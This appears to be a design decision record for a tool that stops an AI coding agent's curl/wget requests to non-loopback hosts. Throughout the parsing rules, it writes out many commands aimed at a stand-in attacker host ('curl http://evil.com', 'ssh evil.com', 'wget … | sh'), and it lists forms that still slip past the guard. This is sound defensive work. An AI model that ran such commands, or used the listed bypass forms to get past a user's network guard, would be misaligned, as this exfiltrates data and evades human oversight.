# ADR 0015: Network guard blocks curl/wget requests to non-loopback hosts

- Status: accepted
- Date: 2026-11-25
- Author: Giuseppe Trisciuoglio
- Issues: [#65](https://github.com/giuseppe-trisciuoglio/pi-prevent-destructive-commands/issues/65), [#167](https://github.com/giuseppe-trisciuoglio/pi-prevent-destructive-commands/issues/167), [#179](https://github.com/giuseppe-trisciuoglio/pi-prevent-destructive-commands/issues/179), [#197](https://github.com/giuseppe-trisciuoglio/pi-prevent-destructive-commands/issues/197), [#201](https://github.com/giuseppe-trisciuoglio/pi-prevent-destructive-commands/issues/201)

## Context

The extension confined file access to the workdir ([ADR 0002](0002-workdir-guard.md))
but let the agent run `curl`/`wget` against any host. That is a channel to
exfiltrate project data or to download and execute untrusted content
(`wget -qO- … | sh`) without the user's consent. The only HTTP client rule
([ADR 0009](0009-effect-based-remote-deletion.md)) covered destructive GitHub
API requests.

Authorization had to follow the existing per-project model (`/git-guards`,
`/workdir-guard`): a flag in the user-managed
`.pi/prevent-destructive-commands.json` that the agent cannot write.

## Decision

`src/rules/network-guard.ts` inspects every `curl` and `wget` invocation in
command position (at the start of a command or after wrappers such as `sudo`,
`env`, `timeout`, `command`, `exec`) and is invoked from `checkTokens`, so it
also covers `bash -c`, `xargs`, `find -exec` and heredoc-executed scripts.

The shell keywords `if`, `then`, `elif`, `else`, `while`, `until`, `do`, `{` and
`!` also introduce a command when the keyword itself is in command position.
The network guard reuses `SHELL_COMMAND_KEYWORDS` from `src/cwd-tracking.ts`
and recursively checks the keyword's position. This covers conditions, loop
bodies, groups, negation and function bodies on one line or several without
treating keyword-shaped arguments as commands: `echo do curl http://evil.com`
stays allowed. The change only adds blocks; loopback and disabled-guard
behavior is unchanged.

Three further shell constructs introduce a command position without being
keywords, wrappers or operators, and are handled in the same backward walk:

- `function <name> {`: the `{` opens a body whose commands are found;
  `f() { … }` was already covered through its parentheses. The name after
  `function` is not a command, so a function named like a client
  (`function curl { echo hi; }`, with or without parentheses, on one line or
  several) stays allowed, while a request inside its body is blocked.
- `coproc`, with or without a name (`coproc curl …`, `coproc NAME curl …`,
  `coproc NAME { curl …; }`): the keyword runs or names the command that
  follows. A word between `coproc` and `{` is the NAME and stays allowed
  (`coproc curl { echo hi; }`), a request inside the body stays blocked.
- `builtin`: it runs the following command directly, alone or stacked with
  `command`.

A redirection written before the command does not end the search for the
command position: the walk skips the redirect operator and its whole target
word, in every written form the tokenizer splits into separate tokens — `>o`, `>|o`,
`>&o`, `{fd}>o`, `<>f`, `<&3`, `2>&1`, `&>o`, `&>>o` — so `>o curl
http://evil.com` and `if 2>&1 curl http://evil.com; then ls; fi` are blocked,
also behind a pipe or a background separator (`a | >o curl http://evil.com`,
`cmd & >o curl http://evil.com`), while the same forms written after the
operands leave the client word an argument of the earlier command (`echo hi
>|o curl http://evil.com` stays allowed, like `cmd &>o curl http://evil.com`
where `&>o` belongs to `cmd`). A client word that is itself a redirect target
stays out of the guard (`grep x > curl http.txt` is not a request). Words
shaped like the constructs keep their meaning as arguments (`echo coproc curl
http://evil.com` stays allowed, because the walk still reaches the ordinary
word `echo`).

The target word is read from the command source with its quotes, escapes,
`$(…)`, `${…}`, backticks and process substitutions, so a target split into
several tokens is skipped as one (`> out-"$i".json curl …`, `> logs/$(date
+%F).log 2>&1 curl …`). A quoted or escaped `>`, `<`, `|` or `&` is not treated
as part of a redirection, and `>|` or `>&` count as one operator only when the
two characters are adjacent: in `cat a | grep ">" | ssh evil.com` the pipe
still separates the commands.

Known limits:

- Blocked although nothing is requested: `>/dev/null command -v curl wget`,
  `2>/dev/null command -v curl wget`, `builtin command -v curl wget` (plain
  `command -v curl wget` is already blocked), and `coproc grep curl x.com` or
  `coproc tail -f curl x.com`, because the word after `coproc` is read as a
  possible NAME.
- Allowed: `sudo -u function curl http://evil.com` (a user named `function`)
  and `X="a b" 2>&1 curl http://evil.com`.
- Blocked although only loopback is named: `curl 2>&1 curl http://localhost`.
  The arguments continue after the redirect, and the first argument word `curl`
  is itself a URL argument of the client, so it is classified like the host of
  `curl curl http://localhost`, which is blocked as a single-label external
  host. The external form `curl 2>&1 curl http://evil.com` is blocked as well.
- Blocked although only loopback is named: a backtick option value
  (`curl -X \`echo POST\` http://localhost:3000` reports the value followed by
  a backtick as an unresolvable target), as on the previous release.
- Allowed, as on the previous release: a leading redirect whose target holds
  several substitutions (`>a$(date)b$(id).log eval "curl http://evil.com"`)
  and an apostrophe target outside double quotes (`> ${x:-it's} curl
  http://evil.com`) can still hide the command behind them.

A client's arguments do not end at a redirection that follows the client: the
argument scan skips every redirection together with its whole target word (the
same forms as before the command), so the target written after it is still
read (`curl -s 2>&1 http://evil.com`, `wget -q &>o http://evil.com`,
`ssh 2>&1 evil.com` are blocked, `curl -s 2>&1 http://localhost` stays
allowed). An input redirection and its target are skipped the same way
(`curl http://localhost < in.txt` stays allowed), including a numbered
descriptor glued to the operator (`http 0<in http://evil.com`,
`ssh 3<in evil.com` are blocked; `ssh -p 22 < in evil.com` keeps `22` as the
port value because the number is not glued to the operator). An input
redirection wherever it stands, also right after an option: the scan removes
it the same way (`curl -s < in.txt http://localhost:3000`,
`wget -q <<< a http://localhost:3000`, `ssh -v < in.txt localhost ls`,
`ssh -p 3>&1 22 localhost` and `curl -X 3>&1 POST http://localhost:3000`
stay allowed, while `ssh -v 0<in.txt evil.com ls` and
`https -v 0<in.txt http://evil.com` are blocked); `curl -X <in
<(echo POST) http://evil.com` stays blocked because the process substitution
supplies the method value. Where the removed redirection was the only thing
between an option and the next word, that word becomes the option value:
`curl -X < in http://evil.com` is allowed because no request is made.

An unquoted `$(…)` substitution that occupies an option value no longer ends
the argument scan: the substitution is part of one word (the shell hands the
client a single argument, glued pieces such as `$(date +%F).html` and
mid-word substitutions such as `a$(date)b$(id).html` included) and the
arguments continue after it. A word that ends with `$` right before the `(`
of a substitution counts, and a process substitution `<(…)` / `>(…)` that is
not itself the target of a redirection is one argument word the same way
(`curl -d @<(echo a) http://localhost:3000` and
`curl -H <(cat h) http://localhost:3000` stay allowed, while
`curl http://localhost < <(cat a)` and `curl http://localhost > >(tee o)`
stay redirects). The substitution is kept as the
option value (`curl -X $(echo POST) http://localhost:3000` stays allowed)
and its content is never read as a target, while the request behind it is
found (`curl -X $(echo POST) http://evil.com`, `curl -sX $(echo POST)
http://evil.com`, `curl -o $(date +%F).html http://evil.com`,
`curl -H $(cat header.txt) http://evil.com` and
`curl -o a$(date)b$(id).html http://evil.com` are blocked);
`curl -K <(echo a) http://localhost:3000` keeps its previous blocked verdict
because the process substitution is the config value. A substitution that
contains its own redirection is still one word: only a nested `(` raises the
depth when the word end is scanned, so `curl -H $(cat <header.txt)
http://evil.com` and `curl -H <in $(cat <header.txt) http://evil.com` are
blocked and their loopback forms stay allowed.

A client written with a relative path in command position is a client too:
`./bin/curl`, `bin/curl`, `../x/ssh` and `~/bin/curl` are matched on their
base name when the word is in command position, for every client. The word
keeps its meaning as an argument (`ls ./bin/curl`, `cd curl/` stay allowed)
and a script whose name merely starts with a client name is not a client
(`./curl.sh http://evil.com` stays allowed).

The apostrophe inside a `${…}` expansion read through the word scan is an
ordinary character, so a redirection target such as `"${x:-it's}"` no longer
makes the whole scan fail: `> "${x:-it's}" 2>&1 curl http://evil.com` is
blocked and its loopback form stays allowed.

The shared command-position walk (`src/cwd-tracking.ts`) skips a redirection
and its whole target word the same way, so a command after a leading redirect
is found by every rule that asks for the command position, not only by the
network guard: `>o eval "curl http://evil.com"` and `2>&1 eval
"curl http://evil.com"` are blocked, while `cmd &>o eval "curl
http://evil.com"` stays allowed (`eval` is an argument of `cmd`, like
`echo hi >|o curl http://evil.com`). The walk reads the leading redirect from
the word scan: the target word of a redirection is only skipped when a real
word of the same command already stands before the redirect, so `echo a
2>&1 shutdown now`, `npm test 2>&1 shutdown now` and `echo a >| o shutdown
now` keep `shutdown` an argument of the earlier command, while `> o shutdown
now` and `ls | > o shutdown now` run `shutdown` as the command and are
blocked by the system guard.

- **Only loopback is trusted**: `localhost`, `*.localhost`, `127.0.0.0/8`,
  `::1`, IPv4-mapped `::ffff:127.x.x.x` and `0.0.0.0`. Private networks,
  link-local (including `169.254.169.254` cloud metadata), unique-local IPv6,
  mDNS `*.local` and single-label names are external: a LAN is not a trust
  boundary the agent should cross without consent.
- **Targets** are positional URLs (with or without scheme), `--url`, proxy
  options (`-x`/`--proxy`, `--preproxy`, `--proxy1.0`, `--socks*`), the
  destination of `--connect-to`, the addresses of `--resolve`, `--doh-url`
  and wget `-B`/`--base`. Option values are skipped using per-client tables of
  value-taking options, so `-H "Host: example.com"` is not a target. For curl
  the table also drives short clusters, which end at the first value-taking
  letter, and `X`/`--request` takes a value: the method of
  `curl -X POST http://localhost:3000` (alone or at the end of a cluster,
  `-sX POST`) is consumed as its option value and is not read as a host, while
  a request to an external host stays blocked with any method. Shell
  redirections around and between the operands are not request targets: the
  argument scan skips every redirection together with its target word and
  continues after it, so a redirection can no longer hide the request
  (`curl -s 2>&1 http://evil.com`, `curl &>o http://evil.com`,
  `curl >|o http://evil.com` are blocked), and an unquoted `$(…)`
  substitution that occupies an option value is one word whose content is
  never a target while the arguments continue behind it
  (`curl -X $(echo POST) http://evil.com` is blocked,
  `curl -X $(echo POST) http://localhost:3000` stays allowed); a process
  substitution that is not a redirection target is one argument word the
  same way (`curl -X <(echo POST) http://evil.com` is blocked), and a
  numbered input descriptor glued to its operator is dropped with the
  redirection (`http 0<in http://evil.com` is blocked). The workdir guard
  still validates redirection destinations independently.
- **Hosts are normalized** through the WHATWG URL parser (`http://<host>`), so
  decimal/hex IPv4 forms (`2130706433`, `0x7f.1`), case and trailing dots do
  not bypass the loopback check. `userinfo@` is stripped
  (`http://localhost@example.com` targets `example.com`).
- **Unknowable targets are blocked**: values with `$`, backticks, `{{…}}`
  (curl variables), globbing characters in the host, and target lists read
  from files (`wget -i`, `curl -K`/`--config`, `curl --url @file`).
- `file://` URLs are ignored (the workdir guard owns file access).
- **Authorization**: `disableNetworkGuard` in the project config (default
  `false`), toggled with `/network-guard [on|off|status]`
  (`src/network-guard-command.ts`). `CheckerOptions.networkGuardEnabled`
  carries the flag; omitted means enabled.
- The GitHub API destructive-request check runs independently and stays
  active when the network guard is disabled.

## Consequences

- With the default config, `curl`/`wget` work only against local services;
  any other request asks the user to run `/network-guard off`.
- Classification is static: no DNS lookup, so a public name that resolves to
  `127.0.0.1` is still blocked, and a hostile name cannot be laundered through
  a local resolver.
- Unknown long options that take a value may make the guard read their value
  as a URL and block conservatively.
- Other network clients (HTTPie/xh, `nc`, `ssh`, `git`, package managers,
  inline interpreters) and proxies configured through environment variables or
  `.curlrc`/`.wgetrc` are out of scope.
- Existing GitHub API tests run with the network guard disabled to keep
  asserting the independent check.
